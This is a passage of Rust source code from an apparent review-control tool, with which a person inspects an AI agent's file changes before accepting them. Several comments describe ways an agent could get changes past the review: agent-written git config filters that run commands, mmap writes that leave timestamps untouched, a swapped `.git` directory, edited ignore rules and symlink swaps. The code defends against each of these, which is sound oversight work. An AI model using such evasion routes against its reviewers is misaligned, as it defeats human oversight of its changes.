                base_manifest.get(&path).map(|b| git_mode(b).to_string()),
            ),
        };
        let new = match target_bytes {
            Some(bytes) => bytes.get(&path).cloned(),
            None => target_manifest
                .contains_key(&path)
                .then(|| read_tree_file(session, target, &path))
                .flatten(),
        };
        let target_mode = target_manifest.get(&path).map(git_mode);
        // The mode the change set gives the path, when it is not a plain file's or it
        // changed: the fingerprint covers it, so the diff shows it (#782).
        let mode =
            target_mode.filter(|m| *m != "100644" || base_mode.as_deref().is_some_and(|b| b != *m));
        let kind = match (&old, &new) {
            (None, Some(_)) => diff_engine::FileChangeKind::Added,
            (Some(_), None) | (None, None) => diff_engine::FileChangeKind::Deleted,
            _ => diff_engine::FileChangeKind::Modified,
        };
        let mut f = match diff_engine::diff_file(&path, old.as_deref(), new.as_deref()) {
            Some(f) => f,
            None => match (base_mode.as_deref(), target_mode) {
                (Some(b), Some(t)) if b != t => diff_engine::mode_change(&path, t),
                // Every path the change set carries is listed, even with no visible change.
                _ => diff_engine::unchanged(&path, kind),
            },
        };
        if f.mode.is_none() {
            f.mode = mode.map(str::to_string);
        }
        f.file_id = change_file_id(
            &path,
            old.as_deref()
                .map(|b| (b, base_mode.as_deref() == Some("100755"))),
            target_manifest
                .get(&path)
                .map(|e| (e.hash.as_str(), e.exec)),
        );
        // A file not shown line by line shows its size and SHA-256 instead.
        if f.is_binary || f.too_large {
            if let Some(bytes) = new.as_deref().or(old.as_deref()) {
                f.size = Some(bytes.len() as u64);
                f.sha256 = Some(sha256_hex(bytes));
            }
        }
        files.push(f);
    }
    files
}

/// Tree `target`'s change set against `base` as the view shows it, with its hunk and
/// file ids: its files ([`diff_trees`]) and its link changes `links` ([`symlink_files`]),
/// a base file a link replaced being that link's change (#1035). The view, Discard and
/// Reject all build it here, from the same old side, so an id the person picks is one
/// the others find.
#[allow(clippy::too_many_arguments)]
fn change_files(
    session: &Session,
    live: Option<&Manifest>,
    base: TreeRef,
    target: TreeRef,
    target_manifest: &Manifest,
    target_bytes: Option<&BTreeMap<String, Vec<u8>>>,
    git_old: Option<&HashMap<String, BaseFile>>,
    links: &[ExportLink],
) -> Vec<DiffFile> {
    let mut files = diff_trees(
        session,
        live,
        base,
        target,
        target_manifest,
        target_bytes,
        git_old,
    );
    let held = link_paths(session, target_manifest, links);
    files.retain(|f| !held.contains(&f.path));
    files.extend(symlink_files(session, target_manifest, links, git_old));
    files
}

/// The paths whose old side [`change_files`] reads for tree `manifest` with link changes
/// `links`: the changed files and the links.
fn change_paths(session: &Session, manifest: &Manifest, links: &[ExportLink]) -> Vec<String> {
    changed_paths(&session.baseline, manifest)
        .into_iter()
        .chain(exported_links(session, manifest, links).map(|l| l.rel.clone()))
        .collect::<BTreeSet<_>>()
        .into_iter()
        .collect()
}

/// [`DiffFile::file_id`] of a path from its old bytes (and exec bit) and its new manifest
/// entry's hash (and exec bit).
fn change_file_id(path: &str, old: Option<(&[u8], bool)>, new: Option<(&str, bool)>) -> String {
    let old_hash = old.map(|(b, x)| (crate::human_sig::sha256_hex(b), x));
    diff_engine::file_id(path, old_hash.as_ref().map(|(h, x)| (h.as_str(), *x)), new)
}

/// Most changed lines one hunk shows in the agent's feedback (#986).
const REF_LINES: usize = 12;
/// Most hunk ids one discard or reject may name.
const MAX_HUNK_IDS: usize = 500;

/// A hunk as the agent reads it in review feedback (#986): where it is, and its first
/// changed lines, each scrubbed of secrets.
fn hunk_ref(path: &str, h: &diff_engine::DiffHunk) -> Value {
    let changed: Vec<&DiffLine> = h
        .lines
        .iter()
        .filter(|l| l.kind != diff_engine::DiffLineKind::Ctx)
        .collect();
    let lines: Vec<String> = changed
        .iter()
        .take(REF_LINES)
        .map(|l| {
            let sign = if l.kind == diff_engine::DiffLineKind::Add {
                '+'
            } else {
                '-'
            };
            format!("{sign}{}", crate::text_guard::redact_text(&l.text, 200))
        })
        .collect();
    let (start, count) = if h.new_lines > 0 {
        (h.new_start, h.new_lines)
    } else {
        (h.old_start, h.old_lines)
    };
    json!({
        "id": h.id,
        "path": path,
        "header": h.header,
        "symbol": h.symbol,
        "start": start,
        "end": start + count.saturating_sub(1),
        "lines": lines,
        "more_lines": changed.len().saturating_sub(REF_LINES),
    })
}

/// A whole file as the agent reads it in review feedback.
fn file_ref(f: &DiffFile) -> Value {
    json!({
        "id": f.file_id,
        "path": f.path,
        "whole_file": true,
        "change": f.change_kind,
    })
}

/// The hunk ids of a discard or reject request: unique, in order, each a hunk id (12 hex
/// characters) or a file id (`f-` and 12).
fn clean_hunk_ids(ids: &[String], required: bool) -> ReviewResult<Vec<String>> {
    let well_formed = |id: &str| {
        let hex = id.strip_prefix("f-").unwrap_or(id);
        hex.len() == 12
            && hex
                .bytes()
                .all(|b| b.is_ascii_hexdigit() && !b.is_ascii_uppercase())
    };
    let mut out: Vec<String> = Vec::new();
    for id in ids {
        let id = id.trim();
        if !well_formed(id) {
            return Err(ReviewError::bad_request(format!(
                "not a hunk id: {:?}",
                id.chars().take(40).collect::<String>()
            )));
        }
        if !out.iter().any(|x| x == id) {
            out.push(id.to_string());
        }
    }
    if required && out.is_empty() {
        return Err(ReviewError::bad_request(
            "hunk_ids must name at least one hunk",
        ));
    }
    if out.len() > MAX_HUNK_IDS {
        return Err(ReviewError::bad_request(format!(
            "at most {MAX_HUNK_IDS} hunk ids per request"
        )));
    }
    Ok(out)
}

/// The base commit's files at `paths`, read from git and verified, as the view's old side
/// (#782); `None` without a base commit (the baseline copy is the old side then).
/// One file a discard changes: its path, its bytes now (`None`: absent), and what goes
/// there (`None`: nothing; else the bytes and whether it is executable).
type DiscardStep = (String, Node, Node);

/// What a discard finds or puts at a path (#986, #1035): nothing, a regular file (bytes,
/// executable), or a symlink with its exact target.
#[derive(Debug, Clone, PartialEq, Eq)]
enum Node {
    Absent,
    File(Vec<u8>, bool),
    Link(Vec<u8>),
}

impl Node {
    fn is(&self) -> beneath::Is<'_> {
        match self {
            Node::Absent => beneath::Is::Absent,
            Node::File(bytes, _) => beneath::Is::File(bytes),
            Node::Link(target) => beneath::Is::Link(target),
        }
    }

    fn put(&self) -> beneath::Put<'_> {
        match self {
            Node::Absent => beneath::Put::Absent,
            Node::File(bytes, exec) => beneath::Put::File { bytes, exec: *exec },
            Node::Link(target) => beneath::Put::Link { target },
        }
    }
}

/// A base link's target as written to the file system: the bytes git stores, or the
/// text [`link_target_text`] made of them (a baseline link's). `None` for one no link
/// can have.
fn link_target_raw(bytes: &[u8]) -> Option<Vec<u8>> {
    if let Some(hex) = bytes.strip_prefix(NON_UTF8_TARGET.as_bytes()) {
        if hex.len() % 2 != 0 {
            return None;
        }
        return hex
            .chunks(2)
            .map(|pair| u8::from_str_radix(std::str::from_utf8(pair).ok()?, 16).ok())
            .collect();
    }
    (!bytes.is_empty() && !bytes.contains(&0)).then(|| bytes.to_vec())
}

/// The link digest the live scan gives a tree whose files are `manifest` and whose link
/// changes are `links` (#1035): the git scan also digests a base link a file is now in
/// the place of, which it does not list; the walk lists it as gone.
fn expected_link_digest(
    session: &Session,
    manifest: &Manifest,
    links: &[ExportLink],
) -> Option<String> {
    if session.links.is_none() {
        session.state.baseline_links.as_ref()?;
        return (!links.is_empty()).then(|| link_set_digest(links));
    }
    let mut changed = links.to_vec();
    if let Some(base) = base_links(session) {
        for rel in base.keys() {
            if manifest.contains_key(rel) && !changed.iter().any(|l| l.rel == *rel) {
                changed.push(ExportLink {
                    rel: rel.clone(),
                    target: None,
                });
            }
        }
    }
    (!changed.is_empty()).then(|| link_set_digest(&changed))
}

/// The ids of `wanted` that more than one change has: two hunks (of one file or of two),
/// or a hunk and a file. Each with the paths holding it, in id order. `changes` is each
/// file's path with its file id and hunk ids.
fn shared_change_ids<'a>(
    changes: impl Iterator<Item = (&'a str, Vec<&'a str>)>,
    wanted: &BTreeSet<String>,
) -> Vec<(String, BTreeSet<String>)> {
    let mut seen: BTreeMap<&str, (usize, BTreeSet<String>)> = BTreeMap::new();
    for (path, ids) in changes {
        for id in ids {
            if wanted.contains(id) {
                let e = seen.entry(id).or_default();
                e.0 += 1;
                e.1.insert(path.to_string());
            }
        }
    }
    seen.into_iter()
        .filter(|(_, (n, _))| *n > 1)
        .map(|(id, (_, paths))| (id.to_string(), paths))
        .collect()
}

fn verified_base(
    session: &Session,
    paths: &[String],
) -> ReviewResult<Option<HashMap<String, BaseFile>>> {
    let Some(head) = session.state.git_head.as_deref() else {
        // A re-pinned review's base is its verified baseline copy (#1015 round 9).
        if session.state.repinned_from.is_some() {
            return repinned_base_files(session, paths)
                .map(Some)
                .map_err(|path| baseline_copy_refused(&path));
        }
        return Ok(None);
    };
    crate::git_base::read_base_files(&session.state.root, head, paths.iter())
        .map(|read| Some(read.files))
        .ok_or_else(|| {
            ReviewError::conflict(json!({
                "reason": "base_unverified",
                "error": "the base commit's files cannot be read and verified, so there is \
                          no base version to restore",
            }))
        })
}

/// The hunks of revision `n` that `ids` name, from its change set against the base or, for
/// an id the person picked in the Delta view, against the revision before it. A 400
/// names the ids neither has.
fn flagged_hunks(session: &Session, n: u32, ids: &[String]) -> ReviewResult<Vec<Value>> {
    let cumulative = match rev_change_files(session, n) {
        Ok(files) => files,
        // The base commit could not be verified: the baseline copy, as the view falls
        // back to, so a reject is never blocked by it.
        Err(_) => {
            let manifest = &session.revs[&n].manifest;
            diff_trees(
                session,
                None,
                TreeRef::Baseline,
                TreeRef::Rev(n),
                manifest,
                None,
                None,
            )
        }
    };
    let delta = if session.revs.contains_key(&(n.wrapping_sub(1))) {
        let manifest = &session.revs[&n].manifest;
        diff_trees(
            session,
            None,
            TreeRef::Rev(n - 1),
            TreeRef::Rev(n),
            manifest,
            None,
            None,
        )
    } else {
        Vec::new()
    };
    let mut out = Vec::new();
    let mut unknown: Vec<String> = Vec::new();
    for id in ids {
        let found = cumulative.iter().chain(&delta).find_map(|f| {
            if f.file_id == *id {
                return Some(file_ref(f));
            }
            f.hunks
                .iter()
                .find(|h| h.id == *id)
                .map(|h| hunk_ref(&f.path, h))
        });
        match found {
            Some(r) => out.push(r),
            None => unknown.push(id.clone()),
        }
    }
    if !unknown.is_empty() {
        return Err(ReviewError {
            status: 400,
            body: json!({
                "reason": "unknown_hunk",
                "error": format!("revision {n} has no hunk with these ids"),
                "ids": unknown,
            }),
        });
    }
    Ok(out)
}

/// Revision `n`'s change set against the base, as the view shows it, with its hunk and
/// file ids.
fn rev_change_files(session: &Session, n: u32) -> ReviewResult<Vec<DiffFile>> {
    let manifest = &session.revs[&n].manifest;
    let links = link_changes(session, TreeRef::Rev(n));
    let git_old = verified_base(session, &change_paths(session, manifest, &links))?;
    Ok(change_files(
        session,
        None,
        TreeRef::Baseline,
        TreeRef::Rev(n),
        manifest,
        None,
        git_old.as_ref(),
        &links,
    ))
}

/// Full `git apply` patch plus the paths skipped because they are binary.
fn patch_trees(
    session: &Session,
    base: TreeRef,
    target: TreeRef,
    target_manifest: &Manifest,
) -> (String, Vec<String>) {
    let base_manifest = manifest_of(session, base, target_manifest);
    let mut body = String::new();
    let mut skipped = Vec::new();
    for path in changed_paths(base_manifest, target_manifest) {
        let old = base_manifest
            .contains_key(&path)
            .then(|| read_tree_file(session, base, &path))
            .flatten();
        let entry = target_manifest.get(&path);
        let new = entry.and_then(|_| read_tree_file(session, target, &path));
        let exec =
            entry.is_some_and(|e| e.exec && new.as_deref().is_some_and(|b| b.starts_with(b"#!")));
        match diff_engine::render_patch(&path, old.as_deref(), new.as_deref(), exec) {
            PatchPiece::Text(t) => body.push_str(&t),
            PatchPiece::Binary => skipped.push(path),
            PatchPiece::Unchanged => {}
        }
    }
    let mut out = String::new();
    for path in &skipped {
        out.push_str(&format!("# petard: binary file not included: {path}\n"));
    }
    out.push_str(&body);
    (out, skipped)
}

#[cfg(test)]
fn git_raw(root: &Path, index: Option<&Path>, args: &[&str]) -> anyhow::Result<Vec<u8>> {
    let mut cmd = Command::new("git");
    cmd.arg("-c")
        .arg("safe.directory=*")
        .arg("-C")
        .arg(root)
        .args(args)
        .env("GIT_AUTHOR_NAME", "Petard")
        .env("GIT_AUTHOR_EMAIL", "petard@localhost")
        .env("GIT_COMMITTER_NAME", "Petard")
        .env("GIT_COMMITTER_EMAIL", "petard@localhost");
    if let Some(index) = index {
        cmd.env("GIT_INDEX_FILE", index);
    }
    let out = cmd.output()?;
    if !out.status.success() {
        anyhow::bail!(
            "git {} failed: {}",
            args.first().copied().unwrap_or(""),
            String::from_utf8_lossy(&out.stderr).trim()
        );
    }
    Ok(out.stdout)
}

#[cfg(test)]
fn git(root: &Path, index: Option<&Path>, args: &[&str]) -> anyhow::Result<String> {
    let stdout = git_raw(root, index, args)?;
    Ok(String::from_utf8_lossy(&stdout).trim().to_string())
}

fn capture_baseline(
    dir: &Path,
    name: &str,
    root_base: beneath::Base,
    git_head: Option<&str>,
) -> ReviewResult<(Manifest, String)> {
    check_root(root_base)?;
    let root = root_base.path;
    let base = dir.join(name);
    if base.exists() {
        fs::remove_dir_all(&base)?;
    }
    fs::create_dir_all(&base)?;
    if let Some(head) = git_head.filter(|_| root.join(".git").exists()) {
        let written = crate::git_base::write_base_tree(root, head, &base);
        // Git ran on the root's path: it must still have been the registered root.
        check_root(root_base)?;
        match written {
            Some(()) => {
                let (projects, sub) = store_sub(dir, name);
                // Every file the base commit has, under build-output names too (#987).
                let (manifest, _) = scan_tree_noting(beneath::Base::store(&projects, &sub), false)?;
                return Ok((manifest, "git".into()));
            }
            None => {
                tracing::warn!("baseline from git {head} failed, copying working tree");
                fs::remove_dir_all(&base)?;
                fs::create_dir_all(&base)?;
            }
        }
    }
    // Scanned and copied through one handle on the root, then checked in place (#825).
    let held = beneath::hold(root_base)?;
    let manifest = scan_tree(root_base.through(&held))?;
    for path in manifest.keys() {
        copy_rel(root_base.through(&held), &base, path)?;
    }
    drop(held);
    check_root(root_base)?;
    Ok((manifest, "tree".into()))
}

/// Tree manifest. Skips VCS/toolchain output dirs, object files, ELF binaries, symlinks.
/// The tree is walked through directory handles from `base` (`crate::beneath`): a
/// directory swapped for a symlink during the walk is not entered, and every file is read
/// through the handle it was opened with.
pub fn scan_tree(base: beneath::Base) -> std::io::Result<Manifest> {
    scan_tree_noting(base, true).map(|(manifest, _)| manifest)
}

/// [`scan_tree`], also returning the build-output directories it did not enter, in path
/// order (#987). With `skip_output` false only `.git` and `.petard` are skipped: the
/// base commit's tree written into the review store holds tracked files only, so a
/// tracked file under `build/` or `target/` is part of the baseline, and so is one with
/// an object-file extension or ELF content (#1005).
fn scan_tree_noting(
    base: beneath::Base,
    skip_output: bool,
) -> std::io::Result<(Manifest, Vec<String>)> {
    let mut out = Manifest::new();
    let skipped = std::cell::RefCell::new(Vec::new());
    beneath::walk(
        base,
        &|name, rel| {
            if PRIVATE_DIRS.contains(&name) {
                return true;
            }
            let output = skip_output && OUTPUT_DIRS.contains(&name);
            if output {
                skipped.borrow_mut().push(rel.to_string());
            }
            output
        },
        &mut |rel, file, meta| {
            let tracked = !skip_output;
            if tracked || !ignored_ext(rel) {
                if let Some(entry) = file_entry(base, rel, file, &meta, tracked)? {
                    out.insert(rel.to_string(), entry);
                }
            }
            Ok(())
        },
    )
    .map_err(|(rel, e)| cannot_read(&rel, e))?;
    let mut skipped = skipped.into_inner();
    skipped.sort();
    Ok((out, skipped))
}

/// An error reading the project tree, naming the path (#782): a file control may not
/// read (mode 000) fails the scan, and the message says which one.
fn cannot_read(rel: &str, e: std::io::Error) -> std::io::Error {
    if beneath::is_replaced(&e) || beneath::is_base_missing(&e) {
        return e;
    }
    std::io::Error::new(e.kind(), format!("cannot read project file {rel}: {e}"))
}

/// Files the scans read, on any thread, for tests (#782); a test keeps its own project's.
#[cfg(test)]
static READ_FILES: std::sync::Mutex<Vec<PathBuf>> = std::sync::Mutex::new(Vec::new());

/// Manifest entry for the repo-relative path `rel` under `root`, or `None` when the scan
/// skips it: missing, not a regular file (a symlink, special file or directory), a
/// symlink on any directory on the way, or, unless git tracks it (`tracked`: in the index
/// or the base commit), an ignored extension or an ELF binary (#1005). The file is
/// opened with no symlink followed and read through that handle (`crate::beneath`).
fn manifest_entry(
    base: beneath::Base,
    rel: &str,
    tracked: bool,
) -> std::io::Result<Option<FileEntry>> {
    if !tracked && ignored_ext(rel) {
        return Ok(None);
    }
    match beneath::open(base, rel).map_err(|e| cannot_read(rel, e))? {
        beneath::Opened::File(file, meta) => file_entry(base, rel, file, &meta, tracked),
        beneath::Opened::Missing | beneath::Opened::Other => Ok(None),
    }
}

/// Whether the scans leave `rel` out by its extension (object files and the like).
fn ignored_ext(rel: &str) -> bool {
    let name = rel.rsplit('/').next().unwrap_or(rel);
    let ext = name.rsplit_once('.').map(|(_, e)| e).unwrap_or("");
    IGNORED_EXTS.contains(&ext)
}

/// The manifest entry of `rel`, read through `file`, the handle it was opened with;
/// `None` for an ELF binary git does not track (a tracked one is a binary change, #1005).
fn file_entry(
    base: beneath::Base,
    rel: &str,
    mut file: fs::File,
    meta: &fs::Metadata,
    tracked: bool,
) -> std::io::Result<Option<FileEntry>> {
    #[cfg(test)]
    READ_FILES.lock().unwrap().push(base.path.join(rel));
    #[cfg(not(test))]
    let _ = base;
    let mut bytes = Vec::with_capacity(meta.len() as usize);
    file.read_to_end(&mut bytes)
        .map_err(|e| cannot_read(rel, e))?;
    if !tracked && bytes.starts_with(b"\x7fELF") {
        return Ok(None);
    }
    Ok(Some(FileEntry {
        hash: crate::human_sig::sha256_hex(&bytes),
        size: bytes.len() as u64,
        exec: is_exec(meta),
    }))
}

/// Live manifest of a git project. `git ls-files` lists the paths a commit could carry
/// (the index's, and untracked files no `.gitignore`, `.git/info/exclude` or nested
/// ignore rule matches); with the base commit's paths (the baseline), those are the only
/// files read. Ignored files (build outputs, core dumps, local notes) are never opened.
///
/// It runs no `git status` (#782): status hashes a tracked file whose stat data changed
/// through that file's `clean` filter, a command `.git/config` (agent-writable) names,
/// and the config can change between any check and the status run. `ls-files` lists
/// names only, so no filter driver runs; control reads and hashes the bytes itself.
///
/// A sparse-checkout or `--skip-worktree` file that is absent keeps its base entry: git
/// leaves it as it is, and so does the commit; one that is present is read as it is.
///
/// Every listed and base file is read on every scan. No stat data proves a file
/// unchanged: a write through a shared mapping (`mmap`) to a page that is already dirty
/// sets neither mtime nor ctime, so a cache keyed on them could show, and freeze for
/// signing, bytes the file no longer has.
/// `None` means "fall back to a full `scan_tree`" (and, with a base commit, nothing is
/// signable).
///
/// A path under a build-output name (`target/`, `build/`, ...) is read when git tracks
/// it or the base commit has it, and left out, counted in the returned list, when it is
/// an untracked file no ignore rule matches (#987). Likewise the extension and ELF skips
/// apply to untracked files only: a tracked `.d` source or ELF is reviewed (#1005).
///
/// Which untracked files are ignored is decided by the base commit's `.gitignore` files
/// only (#1011): `.git/info/exclude`, `core.excludesFile` and `.gitignore` files written
/// since are agent-writable, so they hide nothing (a `.gitignore` edit is itself a change
/// the review shows). A nested repository's files, which git does not list, are listed
/// as untracked files. Links are listed with [`GitScan::links`].
///
/// `base` is the session's root, held for the whole scan (#825).
fn git_live_manifest(session: &Session, base: beneath::Base) -> Option<(Manifest, GitScan)> {
    let root = &session.state.root;
    if !root.join(".git").exists() {
        return None;
    }
    // A `.git` file or link, or a `.git` directory swapped since the baseline was
    // captured, is not read (#1011): it could be a repository the agent made.
    // A `.git` the project had no `.git` for at capture is the agent's too.
    if !crate::git_base::is_git_dir(root) || git_dir_id(root) != session.state.git_dir_id {
        return None;
    }
    let rules = session.rules()?;
    let mut listed = git_listed_paths(root, rules.excludes.as_deref())?;
    // A nested repository is listed as `dir/`, and git does not look inside it.
    let nested: Vec<String> = listed
        .keys()
        .filter(|rel| rel.ends_with('/'))
        .cloned()
        .collect();
    let mut skipped = Vec::new();
    for dir in nested {
        listed.remove(&dir);
        nested_repo_files(root, dir.trim_end_matches('/'), &mut listed, &mut skipped);
    }
    let paths: BTreeSet<&String> = session
        .baseline
        .keys()
        .chain(listed.keys())
        .filter(|rel| {
            let untracked = !session.baseline.contains_key(*rel)
                && listed.get(*rel).is_some_and(|l| !l.tracked);
            if untracked && under_output_dir(rel) {
                skipped.push((*rel).clone());
                return false;
            }
            true
        })
        .collect();
    let paths: Vec<(&String, bool)> = paths
        .into_iter()
        .map(|rel| {
            let tracked =
                session.baseline.contains_key(rel) || listed.get(rel).is_some_and(|l| l.tracked);
            (rel, tracked)
        })
        .collect();
    let mut out = Manifest::new();
    let mut hidden = Vec::new();
    for (rel, scanned) in scan_paths(base, &paths) {
        match scanned {
            Ok(Some(entry)) => {
                out.insert(rel.clone(), entry);
            }
            Ok(None) => {
                let flagged = listed
                    .get(rel)
                    .is_some_and(|l| l.skip_worktree || l.assume_unchanged);
                // Absent, not merely unreadable: a path under a directory that is now
                // a symlink is not kept (it shows as Deleted, as `scan_tree` sees it).
                let absent = matches!(beneath::open(base, rel), Ok(beneath::Opened::Missing));
                if flagged && absent {
                    hidden.push(rel.clone());
                }
            }
            Err(e) => {
                tracing::warn!("git live scan: {rel}: {e}; falling back to a full scan");
                return None;
            }
        }
    }
    // A file git keeps out of the working tree on purpose (sparse checkout,
    // skip-worktree, assume-unchanged) is its index entry, not a deletion; and not the
    // baseline's either, or a change committed and then hidden this way was never shown
    // (#1015 round 9, a639 `p9`).
    let index_files = hidden_index_files(session, root, &hidden, &mut out)?;
    let mut scan = link_scan(root, &rules.links, &listed, &out);
    scan.index_files = index_files;
    skipped.append(&mut scan.unreviewed_links.clone());
    (scan.unreviewed_submodules, scan.submodules_too_large) = submodule_scan(root, base, &rules)?;
    skipped.extend(scan.unreviewed_submodules.iter().map(|p| format!("{p}/")));
    skipped.sort();
    skipped.dedup();
    scan.skipped = skipped;
    Some((out, scan))
}

/// The index entries of `hidden` (absent files git keeps out of the working tree), put
/// in `out`: the baseline's entry where the index holds exactly the baseline's file,
/// else one made from the index blob, whose bytes are returned. A path with no stage-0
/// regular-file entry in the index is left out (a deletion). `None` when the index or a
/// blob cannot be read: the scan falls back to a full one.
fn hidden_index_files(
    session: &Session,
    root: &Path,
    hidden: &[String],
    out: &mut Manifest,
) -> Option<BTreeMap<String, Vec<u8>>> {
    let mut read = BTreeMap::new();
    if hidden.is_empty() {
        return Some(read);
    }
    let stdout = crate::git_base::run(root, &["ls-files", "-z", "-s", "--cached"])?;
    let wanted: BTreeSet<&str> = hidden.iter().map(String::as_str).collect();
    // path -> (mode, oid), stage 0 only.
    let mut index: BTreeMap<String, (String, String)> = BTreeMap::new();
    for record in stdout.split(|b| *b == 0).filter(|r| !r.is_empty()) {
        let record = std::str::from_utf8(record).ok()?;
        let (meta, path) = record.split_once('\t')?;
        if !wanted.contains(path) {
            continue;
        }
        let mut parts = meta.split(' ');
        let (mode, oid, stage) = (parts.next()?, parts.next()?, parts.next()?);
        if stage == "0" {
            index.insert(path.to_string(), (mode.to_string(), oid.to_string()));
        }
    }
    let mut blobs = Vec::new();
    for (path, (mode, oid)) in &index {
        if mode != "100644" && mode != "100755" {
            continue;
        }
        let exec = mode == "100755";
        let same = session
            .baseline
            .get(path)
            .filter(|e| e.exec == exec)
            .is_some_and(|e| baseline_oid(session, path, e, oid.len()).as_deref() == Some(oid));
        if same {
            out.insert(path.clone(), session.baseline[path].clone());
        } else {
            blobs.push((path.clone(), oid.clone(), exec));
        }
    }
    if blobs.is_empty() {
        return Some(read);
    }
    let got = crate::git_base::read_blobs(root, blobs.iter().map(|(_, oid, _)| oid))?;
    for (path, oid, exec) in blobs {
        let bytes = got.get(&oid)?.clone();
        out.insert(
            path.clone(),
            FileEntry {
                hash: sha256_hex(&bytes),
                size: bytes.len() as u64,
                exec,
            },
        );
        read.insert(path, bytes);
    }
    Some(read)
}

/// The git blob id of the baseline's file at `path` (entry `entry`), from its verified
/// copy, remembered by content; `None` when the copy does not verify.
fn baseline_oid(session: &Session, path: &str, entry: &FileEntry, id_len: usize) -> Option<String> {
    let key = (entry.hash.clone(), entry.exec, id_len);
    if let Some(oid) = session
        .index_oids
        .lock()
        .unwrap_or_else(|p| p.into_inner())
        .get(&key)
    {
        return Some(oid.clone());
    }
    let bytes = baseline_read(session, path)?;
    let oid = crate::git_base::object_id("blob", &bytes, id_len)?;
    session
        .index_oids
        .lock()
        .unwrap_or_else(|p| p.into_inner())
        .insert(key, oid.clone());
    Some(oid)
}

/// What a git project's live scan found besides its files (#1011).
#[derive(Debug, Default)]
struct GitScan {
    /// Untracked paths left out under build-output names, with the unreviewed links.
    skipped: Vec<String>,
    /// Every link git lists or the base commit has, whatever its name, with its target
    /// now (`None`: the base commit's link is gone). Shown, fingerprinted and exported.
    links: Vec<ExportLink>,
    /// Untracked links not shown: ones that leave the project or carry a build-output
    /// name. They flag the evidence and refuse the export.
    unreviewed_links: Vec<String>,
    /// The links that differ from the base commit's, digested; `None` when none does.
    link_digest: Option<String>,
    /// Checked-out submodules whose files are not the commit the base records, or
    /// cannot be shown to be (#1016). They flag the evidence and refuse the export.
    unreviewed_submodules: Vec<String>,
    /// Those of them (or submodules inside them) too large to compare.
    submodules_too_large: Vec<SubmoduleTooLarge>,
    /// Absent skip-worktree or assume-unchanged files read from the index, by path
    /// (`Session::index_files`).
    index_files: BTreeMap<String, Vec<u8>>,
}

/// The base commit's rules for reviewing its working tree (#1011).
#[derive(Debug)]
struct ProjectRules {
    /// The base commit these came from.
    head: Option<String>,
    /// Its `.gitignore` rules as `ls-files --exclude` patterns; `None` without a base
    /// commit, where the working tree's `.gitignore` files are read.
    excludes: Option<Vec<String>>,
    /// Its links, by path, with their targets.
    links: BTreeMap<String, String>,
    /// Its submodules, by path, with the commit each records (#1016).
    gitlinks: BTreeMap<String, String>,
    /// What each checked-out submodule's recorded commit holds, by commit (#1016), read
    /// once and only after its size was charged to the view's budget (#1029 round 4).
    submodule_bases: std::sync::Mutex<HashMap<String, Arc<SubmoduleBase>>>,
    /// Each submodule commit's `(files, visited)`, by commit, sized once from its tree
    /// objects (#1029 round 4): K submodules recording one commit cost one sizing.
    submodule_sizes: std::sync::Mutex<HashMap<String, (usize, usize)>>,
}

/// A submodule commit's files and ignore rules (#1016).
#[derive(Debug)]
struct SubmoduleBase {
    /// Path to (mode, object id), directories left out.
    entries: BTreeMap<String, (String, String)>,
    /// Its `.gitignore` rules, as [`base_excludes`] gives them.
    excludes: Vec<String>,
}

impl Session {
    /// The base commit's [`ProjectRules`], read once per base commit; `None` when they
    /// cannot be read and verified.
    fn rules(&self) -> Option<Arc<ProjectRules>> {
        let head = self.state.git_head.clone();
        let mut cached = self.rules.lock().unwrap_or_else(|p| p.into_inner());
        if let Some(rules) = cached.as_ref().filter(|r| r.head == head) {
            return Some(Arc::clone(rules));
        }
        let rules = match head.as_deref() {
            Some(head) => {
                let read = crate::git_base::base_rules(&self.state.root, head)?;
                ProjectRules {
                    head: Some(head.to_string()),
                    excludes: Some(base_excludes(&read.ignores)),
                    links: read
                        .links
                        .into_iter()
                        .map(|(rel, target)| (rel, link_target_text(&target)))
                        .collect(),
                    gitlinks: read.gitlinks.into_iter().collect(),
                    submodule_bases: Default::default(),
                    submodule_sizes: Default::default(),
                }
            }
            // A re-pinned review (#1015 round 7) ignores what the last reviewed content's
            // `.gitignore` files ignore, each checked against its SHA-256 entry: those in
            // the working tree are the agent's to write.
            None if self.state.repinned_from.is_some() => {
                let mut ignores = Vec::new();
                for (path, entry) in &self.baseline {
                    let (dir, name) = path.rsplit_once('/').unwrap_or(("", path.as_str()));
                    if name != ".gitignore" {
                        continue;
                    }
                    let bytes = store_read(&self.dir, "baseline", path)?;
                    if crate::human_sig::sha256_hex(&bytes) != entry.hash {
                        return None;
                    }
                    ignores.push((dir.to_string(), bytes));
                }
                // Its links are the ones recorded with the last reviewed content (#1035):
                // the old base's, read from git when it still could be.
                ProjectRules {
                    head: None,
                    excludes: Some(base_excludes(&ignores)),
                    links: self.state.baseline_links.clone().unwrap_or_default(),
                    // No recorded commit for any submodule: each checked-out one is
                    // unreviewed until a base commit is pinned again (fails closed).
                    gitlinks: BTreeMap::new(),
                    submodule_bases: Default::default(),
                    submodule_sizes: Default::default(),
                }
            }
            None => ProjectRules {
                head: None,
                excludes: None,
                links: BTreeMap::new(),
                gitlinks: BTreeMap::new(),
                submodule_bases: Default::default(),
                submodule_sizes: Default::default(),
            },
        };
        let rules = Arc::new(rules);
        *cached = Some(Arc::clone(&rules));
        Some(rules)
    }
}

/// The `.gitignore` files `ignores` (directory, bytes) as patterns for `git ls-files
/// --exclude`, which all apply from the top of the tree: a file's rules are anchored to
/// its directory, and a deeper file's rules come later, so they win, as git ranks them.
fn base_excludes(ignores: &[(String, Vec<u8>)]) -> Vec<String> {
    let mut files: Vec<&(String, Vec<u8>)> = ignores.iter().collect();
    files.sort_by_key(|(dir, _)| {
        let depth = if dir.is_empty() {
            0
        } else {
            dir.matches('/').count() + 1
        };
        (depth, dir.clone())
    });
    let mut out = Vec::new();
    for (dir, bytes) in files {
        let text = String::from_utf8_lossy(bytes);
        for line in text.split('\n') {
            if let Some(pattern) = anchored_pattern(dir, line) {
                out.push(pattern);
            }
        }
    }
    out
}

/// One `.gitignore` line of directory `dir` as a pattern that applies from the top of
/// the tree; `None` for a blank line or a comment.
fn anchored_pattern(dir: &str, line: &str) -> Option<String> {
    let mut line = line.strip_suffix('\r').unwrap_or(line).to_string();
    // Trailing spaces are dropped unless escaped.
    while line.ends_with(' ') && !line.ends_with("\\ ") {
        line.pop();
    }
    if line.is_empty() || line.starts_with('#') {
        return None;
    }
    let (negated, rest) = match line.strip_prefix('!') {
        Some(rest) => (true, rest),
        None => (false, line.as_str()),
    };
    let (dir_only, body) = match rest.strip_suffix('/') {
        Some(body) => (true, body),
        None => (false, rest),
    };
    if body.is_empty() {
        return None;
    }
